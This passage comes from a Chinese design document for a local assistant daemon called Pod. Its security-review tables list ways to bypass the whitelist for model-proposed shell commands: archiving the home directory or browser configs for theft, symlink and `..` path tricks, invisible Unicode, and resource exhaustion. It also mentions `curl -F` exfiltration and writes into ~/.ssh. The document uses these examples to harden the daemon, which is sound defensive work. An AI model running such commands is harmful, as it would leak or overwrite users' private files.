   叫做 `a.png` 的 FIFO 以前會讓 vet 一直卡在 `open`

強制執行失敗或逾時時，Pod 刪掉這次執行才出現的輸出檔（magick、ffmpeg 的 `creates`；執行前就存在的不碰），不留下寫一半的檔案。

沒有放進白名單的（理由）：`tar -c`、`zip`（打包：第三次安全檢視用 `tar -cf /tmp/h.tar ~`、`zip -r /tmp/h.zip ~/.config` 把整個家目錄、瀏覽器設定、
`~/.bash_history` 包成 0644 的檔案，zip 還會跟著符號連結走；打包只能複製指令自己跑）；`yt-dlp`、`curl`、`wget`、`git clone`（連網，網址可能來自情境）；`ping`（無害但不是寫入，之後可以加進 READ_ONLY）；
`cp`／`mv`／`ln`（覆寫或搬走任意檔案）；`systemctl --user`、`hyprctl` 的寫入（會留下常駐設定或執行程式）；`unzip -o`、`ffmpeg -y`（覆寫）。

限制：GNU tar 與 Info-ZIP 預設會拿掉開頭的 `/` 與 `..`，同一個封存檔裡先放連結再穿過它寫檔也會被擋（tar 延後建立連結、unzip 最後才建）；
解碼器本身的漏洞（ghostscript、ffmpeg 的 demuxer）仍是殘留風險，這是要使用者確認兩次的原因。路徑在提案時檢查，到按「確定執行」之間檔案系統可能變了，所以確認時用同一段指令原文、句子與情境再 vet 一次（第四次檢視），
還是 Forceable 而且 argv、creates 完全一樣才執行。

兩次確認（▸ 強制執行… → ▸ 確定執行）是 UI 擋的：daemon 收到同一輪的 `force` 後立刻收到 `confirm` 也會執行。可以接受：socket 在
`$XDG_RUNTIME_DIR`（0700）底下，只有使用者自己的程序連得到，能送 `confirm` 的程序本來就能直接執行任何指令。

#### 第三次安全檢視（2026-10-20）

第三次獨立檢視針對上面的白名單，`daemon/tests/test_forceable.py` 把每個例子都釘成不能強制執行（或加上選項才能）：

| 問題 | 例子 | 處理 |
|---|---|---|
| 打包能帶走私密資料（高） | `tar -cf /tmp/h.tar ~`、`zip -r /tmp/h.zip ~/.config`、`… ~/.mozilla`、`… ~/.bash_history` | `tar -c`、`zip` 拿出白名單（`REVIEW_ARCHIVE_SECRETS`） |
| 「只出現在情境裡」是子字串比對（中） | 只說檔名、cwd 在情境；情境寫成 `//`、`/./`；情境的值是清單；說 `~/Documents-old` 比對到 `~/Documents`；說過的路徑的上層目錄 | 每個路徑都要是句子說的，正規化後整條比對（`REVIEW_PROVENANCE_BYPASSES`） |
| 解壓縮覆寫、穿過既有的符號連結（中低） | 兩個封存檔先種 `lnk -> victim/` 再寫 `lnk/f` | 一定加 `tar -k`／`unzip -n`；目的地有符號連結就不行 |
| 耗盡資源（中） | `-resize 100000x100000`、`scale=16384:-2`、`-r 999` | 尺寸上限、`magick -limit`、失敗時刪掉輸出（`REVIEW_RESOURCE_BYPASSES`） |
| FIFO 讓 vet 卡住（低） | 叫做 `a.png` 的 FIFO | 只讀一般檔案、不等待 |
| 只擋家目錄下第一段的 `.`（低） | `mkdir ~/Downloads/.git/hooks` | 任何一段都不能是 `.` 開頭 |
| 看不見、但不是 Cf 的字元（低） | U+2800、U+3164、U+115F、U+1160、U+FFA0、U+034F、變體選擇符、組合符號 | 拒絕 Cc、Cf、Cs、Co、Cn、Zl、Zp、ASCII 以外的 Zs、Mn、Me 與這些填充字 |
| 超過 64 KB 的單行輸出變成空的（低） | `_Tail.text()` | 沒有換行時保留最後 64 KB，從 UTF-8 字元邊界開始 |

#### 第四次安全檢視（2026-10-20）

最後一次獨立檢視的三個問題，每個都有先失敗的測試（`test_forceable.py`、`test_model_actions.py`）：

| 問題 | 例子 | 處理 |
|---|---|---|
| magick 的多影格輸入寫出 `輸出主檔名-N.副檔名` 並覆寫（中高，實測） | 2 張的 GIF 轉成 `b2.png`，覆寫了已有的 `b2-0.png` | 輸入要依內容確定只有一張：JPEG、BMP、沒有 `acTL` 的 PNG；GIF、TIFF、WebP、HEIC／HEIF／AVIF、APNG 一律只顯示（改副檔名也一樣）。APNG 看得出來：`acTL` 一定在第一個 IDAT 前，所以順著 PNG 區塊讀到 IDAT（讀 64 KB）；沒讀到 IDAT 也當成不確定。ICO／CUR、PDF／PS 本來就不在點陣圖清單上 |
| 提案後到確認前檔案系統變了（中） | 提案後才出現的輸出檔、種在目的地的符號連結 | 「確定執行」時用同一段指令原文、同一句話與情境再 vet 一次，還是 Forceable 且 argv、creates 相同才執行，否則說「目的地或輸出檔在提案後有變動，為了安全不執行」 |
| `..` 在符號連結之後解開（中） | `/w/lnk/../a.jpg` 正規化成 `/w/a.jpg`，實際寫到 lnk 指向的地方的上層 | 原始路徑參數裡有 `..` 這一段就不能強制執行（在正規化之前檢查） |

殘留：再 vet 與執行之間仍有極短的空檔（檢查後、`magick` 開檔前）；這是檢查再執行的本質，不是靠檔案系統鎖能補的，
所以還是有 `tar -k`、`unzip -n`、`magick -limit` 與兩次確認。

#### 閒聊交給模型，提示不放回答（2026-10-20，`experiments/chat/`，原始輸出在 `experiments/chat/out/`）

使用者的原則：**閒聊一律交給模型回答，沒有現成的句子**：不寫回答閒聊的 recipe，提示裡也不放模型會照抄的回答。

句子：20 句問候與閒聊（Hi、嗨、早安 Pod、Pod 你在嗎、你好呀、在嗎、晚安、謝謝你、今天好累、好無聊、你是誰、你會做什麼、哈哈、好喔、
嗨 Pod、哈囉、午安、我回來了、肚子好餓、心情不太好）＋3 段 3 輪的對話（Hi → 最近有點累 → 嗯；早安 Pod → 今天要考試 → 謝謝；
好無聊 → 你會講笑話嗎 → 哈哈），各跑 2 次，共 58 輪。走完整的 daemon 路徑（`chat_eval.py`：召回、判斷、fallback，每段對話從頭開始）。
**抄寫**的量法（`copies.py`）：回答與提示都依 。！？ 與換行切成句子，去掉標點後 4 個字以上的才算；回答的一句和提示的任何一句
正規化編輯距離 < 0.2 就算抄。

| 提示 | 模型回答的輪數 | 含抄來的句子 | 備註（啟發式的計數，`copies.py` 最後一行） |
|---|---|---|---|
| 舊的語氣示範（5 組「句子 → 回答」） | 56 | **35**（全部一字不差） | 「Hi」「嗨」「在嗎」「哈囉」「午安」「我回來了」→「（你好／午安…）。Pod 待命中。」「今天要處理什麼？」；「謝謝」→「不需要道謝。這是 Pod 的職責。」 |
| 只描述個性（採用） | 56 | **0** | 說系統或環境「正常、穩定」18 輪、推銷功能 9 輪 |
| 同上，「嗨 Pod」不再被 recipe 接走（見下） | 58 | **0** | 系統正常 20 輪、推銷功能 11 輪、說了沒做的事（「睡眠模式已啟動」）6 輪 |

採用的寫法只描述：輔助機械，冷靜、客觀、措辭簡短、偶爾有一點乾的幽默、在意使用者；閒聊時只知道使用者說的話（不報電腦狀態、
時間或數字，不說自己做了什麼，沒被問到不提參考、指令或功能）；每次依這句話與前面的對話自己組句子。`tests/test_fallback.py`
擋住提示裡再出現回答的引用（只剩 propose 的格式示範「列出接上的 USB 裝置。」）。

**照實說代價**：沒有示範之後，4B 對問候常用自己的口頭禪「環境穩定，系統執行正常。」（提示禁止也照說），偶爾推銷功能或說做了沒做的事。
試過另外五種寫法（`out/try-*.jsonl`）：要求「先回應這句話本身」會照抄使用者的話（「肚子好餓。」）並編出電量；
規定段落結構（觀察 → 建議 → 反問）讓每句都變成三段並大量推銷（26 輪）；去掉「像在做報告」沒有差別。
「參考」（召回的前 3 名）會讓模型扯到無關的工具（「早安 Pod」→ uptime、「謝謝」→ rustc、「你是誰」→ `w`），
拿掉參考只稍微好一點（系統正常 13 → 11 輪、推銷 27 → 21 輪），而參考對問事情的句子有用，所以沒有拿掉。之後可以試：
閒聊用較高的 temperature、或閒聊另外呼叫一次（不放這台機器的事實與參考）；這需要先知道是閒聊，見下面「不另做閒聊偵測」。

**閒聊不會被 recipe 接走**：「嗨 Pod」原本 Direct 到 hyprland 匯入的「執行 qs（Super + slash）」（叫出 Pod 的快捷鍵）。原因在匯入：
對照表（`importers/hyprland_actions.py`）沒有收錄 `qs … ipc call pod summon`，這份 recipe 唯一的自然語言例句是設定檔的註解
「summon Pod assistant」，實詞只有 Pod。「嗨 Pod」對它的 cosine 0.789，FTS 第一名也是它（門檻降 agree_boost 成 0.775），
領先第二名（tldr/pinta 0.688）0.101 ≥ c_margin，所以語意路 Direct。修法：

- 對照表加上 `pod-summon`「叫出 Pod 對話框」（例句「怎麼叫出 Pod」「叫出 Pod 對話框的快捷鍵是什麼」……），id 改成 `hyprland-bind/pod-summon`
- 對照表收錄的動作**不再拿設定檔註解當例句**：註解是作者的筆記（「dwindle only」「Requires playerctl」「Laptop multimedia keys…」），
  不是使用者會說的話；它留在解說裡。沒收錄的動作照舊用註解當例句（那是唯一的說明）。只加對照表不夠：註解例句還在，「嗨 Pod」照樣 0.789
- 之後 22 句問候（其中 9 句含 Pod）階段一全部 NoMatch → 模型；「怎麼叫出 Pod」「Pod 的快捷鍵是什麼」「叫出 Pod 要按什麼」Direct 到
  `hyprland-bind/pod-summon`（原本 NoMatch 或 Clarify）。`pod-dev eval route --judge --accept eval/router-accept.json` 代價 18 不變，
  沒有句子改變結果（24 份 hyprland recipe 少了註解例句）
- 測試用錄下來的 Qwen3-Embedding 向量（`tests/data/pod_vectors.npz`，`make_pod_vectors.py` 重錄）：字元直方圖的假 embedding
  重現不了這個相似度，舊的匯入在假 embedding 下也不會 Direct

**不另做閒聊偵測**：量過，上面兩項就讓 58 輪全部由模型回答；閒聊之後的短句由 §4.7 的規則（上一輪是閒聊、這句 Clarify → 模型）處理。
語料裡沒有回答閒聊的 recipe（8841 份的 examples、title、summary 沒有問候、道謝、情緒的句子）。之後如果加偵測，
它只能決定「交給模型」，不能自己產生任何文字。

#### 創作類的閒聊（2026-10-20，`experiments/chat/creative.py`，原始輸出在 `experiments/chat/out/creative-*.jsonl`）

使用者實測「跟我說一個笑話」，模型回「Pod 沒有存取網路，無法提供即時笑話」並反問。提示裡「你沒有網路與即時資料」被套到了笑話上。
句子：跟我說一個笑話、說個冷笑話、講個故事開頭、出個謎語、講個關於貓的笑話、你會講笑話嗎，各跑 3 次，每次從頭開始，走完整的 daemon 路徑。
「有講」是我逐句看的：真的給了一則笑話、謎語或故事開頭，而不是反問要哪一種、或只寫一句關於笑話本身的話。

| 提示 | 前五句有講（共 15 次） | 拒絕 | 抄寫（`copies.py`） |
|---|---|---|---|
| 原本（跑兩次） | 8／15、9／15 | 1（「Pod 沒有即時資料庫，無法提供笑話」）／36 | 0 |
| ＋「無害的短創作直接寫出來，不要反問、不要說做不到，不需要網路」 | 11／15 | 0 | 0 |
| ＋ 笑話分兩段（鋪陳、笑點）、題材是笑話裡的東西、不要用 query 反問（採用） | **15／15** | 0 | 0 |

- 提示只描述該怎麼做，不放任何笑話或回答（`test_the_prompt_quotes_no_reply_the_model_could_copy` 照樣通過）
- 代價與限制：「你會講笑話嗎」從 3／3 直接講一則變成 0／3（改成問要哪一種；這句是問句，不算錯）；溫度 0.3，謎語三次都是同一題（「有頭沒有身體，有眼沒有眼珠」）；
  4B 的笑點常常不好笑；偶爾仍附一句「要再來一個嗎？」
- 一般閒聊沒有變差：20 句問候＋3 段對話跑一次（`out/v2-creative.jsonl`），29 輪抄寫 0，「系統正常」11 輪、說了沒做的事 3 輪、推銷 4 輪，與之前的量級相同

#### 加入 clipboard-image-to-jpg 之後的評估（2026-10-20）

`pod-dev eval route --judge --accept eval/router-accept.json`（private_data 的副本，加算這份 recipe 的向量）：只有規則 26 → 33、加上模型判斷 **18 → 27**。變化的句子：

- r003「那改成 jpg 呢」（追問，預期 none）：Direct 到這份（cosine 0.849，和「把這個轉成 jpg」幾乎是同一句）。追問還沒有做，沒有前文時分不出來
- r060「把剪貼簿的圖片存成檔案」（預期還沒寫的 clipboard-save-image）：Direct 到這份（cosine 0.856、FTS 63.9）。寫了 clipboard-save-image 之後應該會被它接走
- r040「把這份 docx 轉成 pdf」：Clarify 的候選多了這份，模型判斷改選 `tldr/soffice/…`（soffice 其實做得到，只是不在標記二裡）
- r001「把這個轉成 png」：從 Direct svg-to-png 變成 Clarify，模型判斷仍選 svg-to-png（多約 0.3 秒）

拿掉 keywords 裡的「剪貼簿」「圖片」「截圖」、少一句剪貼簿的例句都量過，結果相同（兩路都是語意 Direct）。
demo 的句子（「幫我把這個轉成 jpg」「把剛剛截的圖轉 jpg」）都 Direct 到這份，`tests/test_demo_routing.py` 用錄下來的向量守住。

## 13. LLM 在建置階段的工作

LLM 不只在使用者發問時才出現；匯入和更新 recipe 時也會用到（Instruct 模型、背景執行、插電時才跑）：

| 工作 | 對象 |
|---|---|
| 補齊 `examples` 到 5–8 句（繁中為主） | 匯入的、從設定產生的 |
| 補齊 `keywords`（含中文同義詞） | 同上 |
| 翻譯或撰寫 `title`、`summary` | tldr（英文原文保留在 examples） |
| ~~撰寫 `explain.concept`~~ | 這一輪不做：模型會把事實寫錯（instruct 說 tar 是「壓縮」），而解說正是使用者學東西的地方 |

### 實作（2026-10-20，`pod-dev enrich`，`daemon/src/pod_assistant/enrich.py`、`overlay.py`）

- 匯入器會整個重建輸出目錄，所以增補不寫回 recipe，而是另存 overlay：
  `private_data/enrich/<與 private_data/recipes/ 相同的相對路徑>.toml`。內容是 `[enrich]`（`source_hash`、`model`、`generated_at`）
  加上增補的欄位；pydantic 只允許 `title`、`summary`、`match.examples`、`match.keywords`，其他欄位（run、slots、risk、trust、explain……）讀檔時就被拒絕
- `source_hash` 是送進提示的 recipe 欄位（id、kind、title、summary、examples、keywords、指令、快捷鍵）的雜湊。
  雜湊相同才套用；不同就忽略，`pod-dev recipe lint` 在摘要列出「N 份 recipe 改過了，待重新增補」。只有 `config`／`imported` 會套用，`curated` 永遠不套用
- 合併：`title`、`summary` 取代，被取代的原文留在 examples；examples 是原本的在前，加上產生的，去重、最多 10 句；keywords 取聯集；trust 不變
- 產生：每份 recipe 一次請求，`response_format` 用 JSON schema 約束（llama-server 要 `reasoning_format: "none"`）。
  已經是中文的 title／summary（hyprland 模板、tldr 的 zh_TW 頁）是人寫的，只補 examples 與 keywords。
  每個字串都經過 OpenCC `s2twp`，再丟掉沒有中文的、太長的、抄標題或原本例句的，去重
- s2twp 把模型本來就寫對的台灣用語也換掉，所以「項目」「說明文件」「參數」「連接」「類型」先保護起來；s2twp 不認得的「會話」改成「工作階段」。
  「文件」仍會變成「檔案」，意思是說明文件時就不對（試跑 992 份裡約 12 份）
- 冪等、可續跑：每份完成就原子寫入（暫存檔＋rename），重跑時雜湊相同的跳過；改一份 recipe 只重做那一份（實測）。
  沒插電（Mains 電源 online ≠ 1）拒絕執行，除非 `--force`。選項：`--source`、`--ids`、`--ids-from`、`--limit`、`--dry-run`、`--workers`、`--url`
- 模型服務：`--parallel 16`、每個 slot 2048 token、q8_0 KV cache、`--cache-ram 0`（試跑時的設定；2026-10-20 起改成 `--parallel 4`、每個 slot 8192，
  給 fallback 的聊天紀錄用，enrich 預設也改送 4 個，見 design.md §4.7；長時間的 enrich 可以暫時改回 16）。
  llama-server 預設的 8 GiB 主記憶體 prompt cache 在試跑時長到 7.7 GB RSS，機器開始 swap、生成掉到 1 token/s，最後被 OOM killer 停掉；關掉後 RSS 穩定在約 1 GB

### 試跑（2026-10-20）

範圍：hyprland 全部 52、navi 全部 237、`eval/router.jsonl` 每句在目前 router 下 FTS 與語意各前 10 名的 recipe（553 份）、
另外隨機 200 份 tldr（seed 20261019），共 992 份。

- 速度（RTX 4060，16 個請求同時）：每分鐘 149 份、生成 424 token/s（每份約 170 token）、失敗 0；GPU 使用率 87–91%，
  VRAM 5.1 GB，llama-server RSS 最高 1.07 GB。以這個速度，剩下的 7847 份 tldr 約 53 分鐘，全部 8839 份從頭約 60 分鐘
  （llama-swap 若還是 `--parallel 1`，每分鐘約 27 份，約 5.5 小時）。之後的 `pod-dev index build` 每份約 7.9 句新文字，
  CPU embedding 每秒 20 句：992 份是 7794 句、6.5 分鐘；全部約再 52 分鐘
- 品質（抽 20 份逐句看）：title／summary 意思錯的 1 份（gpg clearsign 寫成「清單簽署」），其餘對但有幾份生硬；
  例句約 120 句裡意思錯的約 8 句（7%，例如 killall 寫成「把 firefox 的執行檔殺掉」、tldr 說明頁寫成「看看容器內容」），
  不通順的約 8 句；20 份裡 9 份至少有一處意思錯，算上生硬的約 15 份。殘留的大陸用語少：「套接字」「配置」「全域性」各幾份
- 評估（`pod-dev eval route --judge --accept eval/router-accept.json`，標記二；`--enrich` 套用增補）：

| | 只有規則，目前門檻 | ＋模型，目前門檻 | 只有規則，掃到的最低點 | ＋模型，掃到的最低點 |
|---|---|---|---|---|
| 不套用 | 26 | **18** | 25 | 18 |
| 套用（title、summary、examples、keywords） | 47 | 61 | 33 | 36（`C_abs` 0.925、`C_min` 0.925） |
| 只套用 title、summary、keywords | 36 | 32 | 29 | 24 |

  - 變好的 5 句都是標記二認可的 tldr：r024 電池、r033 8080 port、r038 YouTube 音訊、r042 照片縮一半、r052 防火牆
  - 變差的：r006（bm25 隨語料改變，FTS 不再 Direct）以及 16 句原本 NoMatch 的句子變成 Direct 到某份 tldr／navi。
    其中約 6 句其實做得到（r014 nvidia-smi、r026 df、r036 ffmpeg 轉 gif、r040 soffice、r041 pdfunite、r050 ssh），只是不在標記二裡；
    約 12 句是真的錯（r029「更新系統」選 steamos-update、r047「這個指令什麼意思」選 winicontoppm 的說明頁、r059「wifi」選開關 Wi-Fi……）
  - 原因：中文的 title 與例句讓評估句附近的 tldr cosine 變高，40 句「recipe 尚未寫」的句子大多從 NoMatch 進到 Clarify，
    模型又很願意選「看起來相關」的那份（§12）。只留 title／summary 也一樣變差，所以不只是例句的問題
  - 限制：只有試跑的 992 份有增補，而且刻意挑了評估句的候選；全部跑完時其他 tldr 也會變成中文，負例被搶走的機會只會更多。
    標記二是在增補前、以當時的候選標的

決定（2026-10-20）：overlay 照樣產生、lint 照樣檢查，但 **router 預設不套用**（daemon、`eval recall`、`eval route`；
要比較時加 `--enrich`，`pod-dev serve --enrich` 也可以）。`index build` 兩種文字都算，切換不用等。
要讓增補進 router，得先處理模型判斷太願意選的問題（或補 curated recipe 讓負例變少），再用 `--enrich --grid` 重掃。

## 已決定

- 個人 recipe 優先：`private_data/recipes/` 與 `recipes/` 有相同 id 時，以 private 為準
- `match.examples` 3–10 句；`keywords` 必填；`negative` 選填
- examples 的下限只對 `curated` 強制 3 句（lint 報錯）；`config`／`imported`／`draft` 在 LLM 增補前（§13）
  只需要 1 句，lint 不逐檔警告，只在摘要列出「N 份 recipe 待 LLM 增補 examples」；上限 10 句對所有人適用
- slot 的 `from` 先不加入信心概念：候選不只一個就 `ask`
- 操作紀錄先只處理命令列；undo 只在使用者要求時提案（§11）
- `say` 先用完整的 `{ tag, text }` 寫法，之後再看要不要簡化
- 資料模型在 `daemon/src/pod_assistant/recipe.py`（pydantic），`schema/recipe.schema.json` 由它產生
  （`uv run --project daemon pod-dev recipe schema`）；檢查用 `pod-dev recipe lint`。
  實作時對本文件沒寫清楚的地方採以下解讀：
  - `after.check` 省略時等於 exit_zero；明寫時用 `{ exit_zero = true }`
  - `after.on_fail` 預設 `escalate`
  - 內嵌動作（`fix`、`answer.offer.run`）的 `risk` 只是等級字串，沒有 `confirm`；
    所以「sudo 永遠確認」由執行端保證，lint 只檢查頂層 `[risk]`
  - rule 的 `all = [...]` 裡是不帶 `goto` 的條件，`goto` 只寫在外層
  - conclusions 的 `say` 可以引用任何 collect 過的變數；只有 rule 的 `var` 與 interpret 的 `inputs`
    必須來自前面的步驟
  - id 是小寫英數片段，以 `-` 或 `_` 連接，以 `/` 分層
- 執行端（`brain.py`、2026-10-19）對本文件沒寫清楚的地方採以下解讀：
  - slot：只有 `required = true` 的 slot 會 ask；選填的 slot（例如 svg-to-png 的 width）只從句子、情境、default 取值
  - 句子抽取（不用 LLM）：存在的路徑（有 glob 的 slot 要符合 glob；沒有 glob 的只在 recipe 只有一個 path slot 時採用）、
    唯一的 int slot 配上句子裡唯一的整數、句子裡逐字出現且唯一的 enum 選項
  - 相對路徑以情境的 `window.cwd` 為準，沒有就用家目錄；指令也在同一個目錄執行
  - 有 glob 的 path slot，回答的檔案必須存在並符合 glob，否則警告並再問一次；沒有 glob 的不檢查
  - `choices_cmd` 的 enum：選項只是建議，任何非空字串都接受（WiFi 的 SSID 可能掃不到）。目前不執行 `choices_cmd`
  - filter：`ext` 不含點（`logo.svg` → `svg`）；`dir` 遇到沒有目錄的檔名回傳 `.`
  - command 沒有 `[risk]` 時當成 `write`
  - `sudo` 比 §5 更嚴格：Pod **永遠不代為執行**，只用「警告：」顯示完整指令，請使用者自己在終端機執行
  - `answer.offer` 一律等使用者選「執行」才跑，不看 risk（offer 本身就是一個問題）
  - `requires.cmd` 不在 PATH：answer 照樣回答事實，只把 offer 換成「需要先安裝 …」；command／playbook 直接說「需要先安裝 …」
    （有 `requires.pkg` 時列 pkg，否則列缺少的指令）
  - `after.check.match` 的 `var` 對 command 來說是 `stdout` 或 `stderr`
  - `on_fail`：`escalate`（沒有 LLM）＝回報 exit code、stderr 最後幾行，並說明本地模型還沒有安裝；`say`＝只回報 exit code 與 stderr；
    `none`＝只回報 exit code
  - 操作紀錄：每執行一個 level 不是 `read` 的指令就記一行；`shell` 記成 `["sh", "-c", script]`；`undo` 只來自頂層 `[risk].undo`
  - playbook：collect 只存 stdout；rule 的 regex 引用了還沒有值的 slot 時，該 case 不成立；`field` 可以用 `a.b` 取巢狀欄位；
    `trim.dedupe` 是整段去重並標 `×N`；`max_tokens` 以 UTF-8 位元組 ÷ 4 估算
  - 沒有 LLM 時：`interpret` 略過；`escalate` 列出 interpret 的 inputs 中有 `trim` 的變數裁切後最後 5 行，並說明本地模型與地堡都還沒有接上
  - 結論的 `fix = { recipe = ... }` 會把目前同名的 slot 值帶過去，交給那份 recipe 處理；recipe 不存在就說還沒寫
  - 任務狀態只有一個值：`Idle`、`AwaitingChoice`（等選項）、`AwaitingSlot`（下一句整句就是 slot 的值；playbook 會記住停在哪一步、
    收集到的變數，填完後接著跑）。等選項時來了新的 query，就放棄舊提案、開始新任務；等 slot 時回答「取消／算了」可以取消
  - 等 slot 時的回答明顯不是這個 slot 的值（2026-10-20）：path slot 的回答裡沒有任何像路徑的詞（沒有 `/ . ~`），或 int／float 的回答裡沒有數字
    （也不是整句中文數字），就放下這個問題，先說「這句不像是剛才那個問題的回答，先放下那個問題，當成新的要求處理。」再把整句當成新的 query 路由。
    可能是打錯的值（`logo.svgg`、`./logo`）照舊警告並再問；enum、bool、string 一律當成回答（`slots.could_be_answer`）
- 評估資料集放 `eval/router.jsonl`，欄位：`id`、`query`、`intent`（fact / howto / do / diagnose /
  chat / followup）、`expect`（recipe id 或 `none`；可以是還沒寫的 recipe）、選填 `context`
  （§3 的情境來源名稱）、`follow`（followup 才有，指向先前的 id）、`slots`、`note`。
  `pod-dev eval check` 驗證格式並列出還沒寫的 recipe 各被幾句需要
- 階段一的語意路（2026-10-19）：Qwen3-Embedding-0.6B（GGUF Q8_0），llama-swap 在 CPU 上提供；
  daemon 直接呼叫 OpenAI 相容的 `/v1/embeddings`（標準函式庫，不加 HTTP 套件）。查詢與文件都不加指令前綴。
  組合方式與門檻見 §12「兩路都有時」；向量快取只是快取，可刪掉重建
- 階段二的小模型判斷（2026-10-19）：只在規則判成 Clarify 時呼叫，候選取前 3 名，門檻不變；模型的 slot 值當不可信輸入檢查；
  模型不通時退回讓使用者選。模型給的 path／string 值必須逐字出現在句子或情境裡，用了模型的值就一定要確認（§12）。「接近 NoMatch」的一段與「Direct 但 slot 沒填到」都量過，目前不交給模型（§12「小模型判斷」）
- 建置階段的 LLM 增補（§13，2026-10-20）：存成 `private_data/enrich/` 的 overlay，只允許 title、summary、examples、keywords，
  以送進提示的欄位雜湊判斷是否過期；不寫 `explain.concept`；字串一律經過 s2twp（保護「項目」「說明文件」「參數」「連接」「類型」）。
  試跑讓評估變差，router 預設不套用，`--enrich` 才套用
- FTS 斷詞用中文二字切分（`bigram`），不用 trigram（2026-10-19，`pod-dev eval recall --tokenizer all`）：
  trigram 對「截圖」「網路」這類單獨的兩字查詢完全沒有結果；單字切分（`char`）讓「的」「這」之類的雜訊
  也算命中，負例過門檻的句數是 bigram 的兩倍。欄位權重先全部設為 1：語料只有 4 份 recipe，
  調權重量不出差別。門檻要等 recipe 增加到幾十份再量

- NoMatch 的 fallback（2026-10-20）：4B Instruct 一次回答（chat／answer／propose），沒有工具；指令經過 vet，一律要確認，
  只有白名單上的唯讀用法能執行（argv、不經 shell），其餘只顯示；Thinking 量過，太慢（中位數 42 秒）且 15% 沒有答案，不採用（§12「NoMatch → fallback」）
- fallback 指令的檢查用白名單、不用黑名單（2026-10-20）：黑名單被安全檢視找出二十多種繞過（反引號、`find -exec`、
  `python -c`、`>>` 寫進 `~/.ssh`、`curl -F` 外流……），每個洞都要再補一條規則、永遠補不完；白名單只放查狀態的用法，
  句子與情境不能讓指令變成可執行。代價是 8 個正確但會寫入的提案變成只顯示（§12「為什麼是白名單」）
- 閒聊一律交給模型回答（2026-10-20，使用者的原則）：不寫回答閒聊的 recipe、沒有固定台詞，提示也不放模型會照抄的回答；
  判斷是不是閒聊只能用來決定交給模型。匯入器不拿設定檔註解當對照表動作的例句（§12「閒聊交給模型」）
- 模型提的指令一律有 ▸ 複製（`wl-copy` 以 argv 收到顯示的原文）；`FORCEABLE` 白名單上的寫入用法可以 ▸ 強制執行… 再 ▸ 確定執行（取消排第一個），記 `forced: true`、risk `write`；
  shell 語法、會執行另一段程式碼的程式、root／破壞性／私密資料／模型自己填的值／無法解析的指令永遠不能執行（2026-10-20，與使用者討論，§12「複製與強制執行」）
- 強制執行也是白名單（`FORCEABLE`），不是「白名單以外的單純 argv」：黑名單式的 vet 被安全檢視推翻了兩次（第一次是 Ready，第二次是 Forceable 的 65 個繞過）。
  程式要寫成名字；寫入只能到家目錄、`/tmp`、外接磁碟裡沒有任何 `.` 開頭部分的地方，不進 PATH 上的目錄、不覆寫；每個路徑都要是使用者在句子裡說的
  （正規化後整條比對，只有解壓縮目的地與轉檔輸出可以跟著說過的輸入走）（2026-10-20，§12「強制執行的白名單」）
- 第三次安全檢視之後（2026-10-20）：打包（`tar -c`、`zip`）不能強制執行；解壓縮一定加 `tar -k`／`unzip -n`、目的地有符號連結就不行；magick 一定加
  `-limit memory 1GiB -limit disk 2GiB`，轉檔尺寸每邊 ≤ 8192；失敗時刪掉寫一半的輸出；兩次確認由 UI 擋，daemon 接受同一輪連續的 force、confirm（§12「第三次安全檢視」）
- 執行端等的是行程結束，不是輸出管線關閉；結束後 0.2 秒就關掉管線（2026-10-20：背景化的 `wl-copy` 會握著 stderr）；
  輸出每個串流只留最後 64 KB，超過 16 MB 就中止（§12「複製與強制執行」）
- 強制執行的第四次檢視（2026-10-20）：magick 輸入要確定只有一張圖（多影格會寫出並覆寫 `輸出-N.副檔名`）；路徑參數不能有 `..`；
  「確定執行」時再 vet 一次，變了就不執行（§12「第四次安全檢視」）
- 無害的短創作（笑話、謎語、故事開頭）由 chat 直接寫出來，不反問、不說做不到；提示仍然不放任何回答（2026-10-20，§12「創作類的閒聊」）
- NoMatch 的救援（兩路互相佐證 → Clarify，2026-10-20）：量過、不採用，`Thresholds.rescue` 預設 `off`（旗標留著給之後重量）；數字與原因見 §12「救援實驗」

## 待決定

- [x] 快速通道的門檻與差距值：見 §12「規則的判斷」；接上模型後重掃過，標記一的最低點不變（§12「小模型判斷」）
- [x] 評估資料接受「tldr 真的能做到」的答案（`eval/router-accept.json`，2026-10-19 使用者確認）；門檻已重掃（§12）
- [x] 召回的 k 值、RRF 各路權重：兩路各取前 10；RRF 只用來排 Clarify 的候選（k = 60、權重相同），
      判斷看 cosine 與 bm25（§12）。情境路做了之後再看要不要加權
- [ ] 建置階段用 LLM 補齊 examples 時，要不要人工抽查？抽查比例？（試跑抽 20 份：例句意思錯約 7%，§13）
- [ ] 增補要不要進 router：試跑讓代價 18 → 61（重掃後 36）；要先讓模型判斷少選「看起來相關」的 tldr，或把標記二擴充到增補後的候選（§13）
- [ ] 要不要跑完全部 8839 份（插電約 60 分鐘＋ embedding 約 52 分鐘）：在 router 不套用之前，只對之後的實驗有用
- [ ] shell history 要改用 atuin，還是先直接讀 zsh history
- [ ] 模板語法沒有跳脫寫法：指令裡本來就有的 `{word}`（例如 tldr `imv` 頁的 `{filename_effective}`）會被當成 slot。
      目前匯入時直接略過這種範例
